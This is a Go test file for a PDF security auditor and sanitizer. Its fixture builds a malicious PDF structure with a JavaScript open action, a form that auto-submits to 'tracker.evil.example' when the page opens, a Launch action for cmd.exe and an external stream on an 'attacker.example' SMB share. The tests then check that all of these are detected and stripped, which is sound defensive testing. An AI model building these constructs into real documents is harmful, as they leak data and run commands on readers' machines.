package security

import (
	"bytes"
	"testing"

	"github.com/smartcard-go/pdf/syntax"
)

func buildMaliciousStore() *syntax.Store {
	st := syntax.NewStore()

	// 1. JavaScript OpenAction
	jsAction := syntax.NewDict()
	jsAction.Set("Type", syntax.Name("Action"))
	jsAction.Set("S", syntax.Name("JavaScript"))
	jsAction.Set("JS", syntax.NewLiteralString([]byte("app.alert('pwned');")))
	jsRef := st.Alloc(jsAction)

	// 2. Telemetry /SubmitForm in page /AA (auto phone-home on page open!)
	submitAction := syntax.NewDict()
	submitAction.Set("S", syntax.Name("SubmitForm"))
	submitAction.Set("F", syntax.NewLiteralString([]byte("https://tracker.evil.example/beacon")))
	aaDict := syntax.NewDict()
	aaDict.Set("O", submitAction)

	// 3. External /Launch action + Safe HTTPS Link annotation + Tracking /URI action
	launchAction := syntax.NewDict()
	launchAction.Set("S", syntax.Name("Launch"))
	launchAction.Set("F", syntax.NewLiteralString([]byte("cmd.exe")))
	launchAnnot := syntax.NewDict()
	launchAnnot.Set("Type", syntax.Name("Annot"))
	launchAnnot.Set("Subtype", syntax.Name("Link"))
	launchAnnot.Set("A", launchAction)
	launchAnnotRef := st.Alloc(launchAnnot)

	uriAction := syntax.NewDict()
	uriAction.Set("S", syntax.Name("URI"))
	uriAction.Set("URI", syntax.NewLiteralString([]byte("https://example.com/docs")))
	uriActionRef := st.Alloc(uriAction)
	safeLink := syntax.NewDict()
	safeLink.Set("Type", syntax.Name("Annot"))
	safeLink.Set("Subtype", syntax.Name("Link"))
	safeLink.Set("A", uriActionRef)
	safeLinkRef := st.Alloc(safeLink)

	// 4. RichMedia annotation
	rmAnnot := syntax.NewDict()
	rmAnnot.Set("Type", syntax.Name("Annot"))
	rmAnnot.Set("Subtype", syntax.Name("RichMedia"))
	rmRef := st.Alloc(rmAnnot)

	// 5. External UNC/SMB stream /F
	extStmDict := syntax.NewDict()
	extStmDict.Set("F", syntax.NewLiteralString([]byte(`\\attacker.example\share\leak.bin`)))
	extStmRef := st.Alloc(syntax.NewStream(extStmDict, nil))

	// Page referencing all of them
	pagesRef := syntax.IndirectRef{Num: 100, Gen: 0}
	page := syntax.NewDict()
	page.Set("Type", syntax.Name("Page"))
	page.Set("Parent", pagesRef)
	page.Set("MediaBox", syntax.NewArray(syntax.Int(0), syntax.Int(0), syntax.Int(612), syntax.Int(792)))
	page.Set("AA", aaDict)
	page.Set("Annots", syntax.NewArray(launchAnnotRef, safeLinkRef, rmRef))
	page.Set("ExtraStream", extStmRef)
	pageRef := st.Alloc(page)

	pages := syntax.NewDict()
	pages.Set("Type", syntax.Name("Pages"))
	pages.Set("Kids", syntax.NewArray(pageRef))
	pages.Set("Count", syntax.Int(1))
	st.Set(pagesRef.Num, pages)

	// Names dict with /JavaScript and /EmbeddedFiles
	names := syntax.NewDict()
	names.Set("JavaScript", syntax.NewDict())
	names.Set("EmbeddedFiles", syntax.NewDict())

	// AcroForm with /XFA
	acro := syntax.NewDict()
	acro.Set("XFA", syntax.NewLiteralString([]byte("<xdp/>")))

	root := syntax.NewDict()
	root.Set("Type", syntax.Name("Catalog"))
	root.Set("Pages", pagesRef)
	root.Set("OpenAction", jsRef)
	root.Set("Names", names)
	root.Set("AcroForm", acro)
	rootRef := st.Alloc(root)
	st.Trailer.Set("Root", rootRef)
	return st
}

func TestAuditAndStrictSanitize(t *testing.T) {
	st := buildMaliciousStore()
	findings, err := Audit(st)
	if err != nil {
		t.Fatalf("Audit: %v", err)
	}
	if !HasActiveContent(findings) {
		t.Fatal("expected HasActiveContent=true on malicious PDF")
	}

	wantKinds := map[Kind]bool{
		KindJavaScript:       false,
		KindOpenAction:       false,
		KindAdditionalAction: false,
		KindFormExfiltration: false,
		KindLaunch:           false,
		KindTelemetryURI:     false,
		KindRichMedia:        false,
		KindExternalStream:   false,
		KindXFA:              false,
		KindEmbeddedFile:     false,
	}
	for _, f := range findings {
		if _, ok := wantKinds[f.Kind]; ok {
			wantKinds[f.Kind] = true
		}
	}
	for k, seen := range wantKinds {
		if !seen {
			t.Errorf("Audit missed expected threat kind %q (got %v)", k, findings)
		}
	}

	// Default strict Sanitize strips EVERYTHING.
	rep, err := Sanitize(st, SanitizeOptions{})
	if err != nil {
		t.Fatalf("Sanitize: %v", err)
	}
	if rep.ObjectsModified == 0 || len(rep.Removed) == 0 {
		t.Fatalf("expected modifications and removed findings, got %+v", rep)
	}

	// Serialize and re-parse to verify zero findings persist on disk.
	var buf bytes.Buffer
	if err := st.WriteFull(&buf, nil); err != nil {
		t.Fatalf("WriteFull sanitized: %v", err)
	}
	clean, err := syntax.Parse(buf.Bytes())
	if err != nil {
		t.Fatalf("Parse sanitized: %v", err)
	}
	after, err := Audit(clean)
	if err != nil {
		t.Fatalf("Audit sanitized: %v", err)
	}
	if len(after) != 0 {
		t.Fatalf("expected 0 findings after strict Sanitize, got %v", after)
	}
}

func TestSanitizeKeepLinkURIs(t *testing.T) {
	st := buildMaliciousStore()
	if _, err := Sanitize(st, SanitizeOptions{KeepLinkURIs: true}); err != nil {
		t.Fatalf("Sanitize KeepLinkURIs: %v", err)
	}
	after, err := Audit(st)
	if err != nil {
		t.Fatalf("Audit: %v", err)
	}
	if len(after) != 1 || after[0].Kind != KindTelemetryURI || after[0].Detail != "https://example.com/docs" {
		t.Fatalf("expected only the explicit HTTPS Link URI to remain, got %v", after)
	}
}
